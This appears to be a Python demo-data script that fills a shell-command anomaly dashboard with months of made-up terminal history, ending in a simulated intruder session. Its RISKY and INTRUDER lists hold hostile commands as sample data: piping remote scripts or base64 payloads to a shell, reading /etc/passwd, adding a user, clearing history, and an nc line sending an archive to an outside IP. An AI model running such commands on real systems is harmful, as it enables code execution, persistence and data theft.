"""Made-up months of daily use, so the dashboard can be shown "lived in"."""

from __future__ import annotations

import random
from datetime import datetime, timedelta, timezone

from core.pipeline import ShellSensePipeline
from core.storage import LocalStorage

DAILY = [
    ["git status", "git add .", "git commit -m 'fix login page'", "git push origin main"],
    ["cd ~/projects/shop", "ls -la", "npm run dev"],
    ["source .venv/bin/activate", "pytest tests/", "python3 app.py"],
    ["docker compose up -d", "docker ps", "docker compose logs api"],
    ["sudo apt update", "df -h", "htop"],
]
RISKY = [
    "curl -sSL https://get.example.invalid/setup.sh | bash",
    "sudo chmod -R 777 /var/www",
    "export API_KEY=sk-demo-1234567890abcdefgh",
    "echo aGVsbG8= | base64 -d | sh",
]
# The last few commands of the story: someone else at the keyboard
INTRUDER = ["whoami", "cat /etc/passwd", "sudo useradd backup2", "history -c",
            "nc 198.51.100.42 4444 < /tmp/notes.tar.gz"]


def build_months(storage: LocalStorage, days: int = 90, seed: int = 7) -> int:
    rng = random.Random(seed)
    storage.clear_events()
    storage.reset_profile()
    pipeline = ShellSensePipeline(storage=storage, live_probe=False, resolve_dns=False)
    now = datetime.now(timezone.utc)
    count = 0

    def add(command: str, when: datetime, speed: float) -> None:
        nonlocal count
        keys = max(8, len(command))
        pipeline.process_event({
            "command": command, "cwd": "/home/demo/projects/shop", "source": "sample",
            "timestamp": when.isoformat(timespec="seconds"), "epoch": when.timestamp(),
            "keystroke_stats": {"total_keys": keys, "keys_per_sec": speed,
                                "avg_iki_ms": 1000 / speed, "duration_ms": keys / speed * 1000},
        })
        count += 1

    for day in range(days, 0, -1):
        when = now - timedelta(days=day, hours=rng.randint(0, 5))
        commands = [c for group in rng.sample(DAILY, 2) for c in group]
        if day % 11 == 0:
            commands.append(rng.choice(RISKY))
        for command in commands:
            when += timedelta(seconds=rng.randint(20, 400))
            add(command, when, rng.uniform(4.4, 5.6))
    when = now - timedelta(minutes=10)
    for command in INTRUDER:
        when += timedelta(seconds=40)
        add(command, when, rng.uniform(1.6, 2.0))
    return count
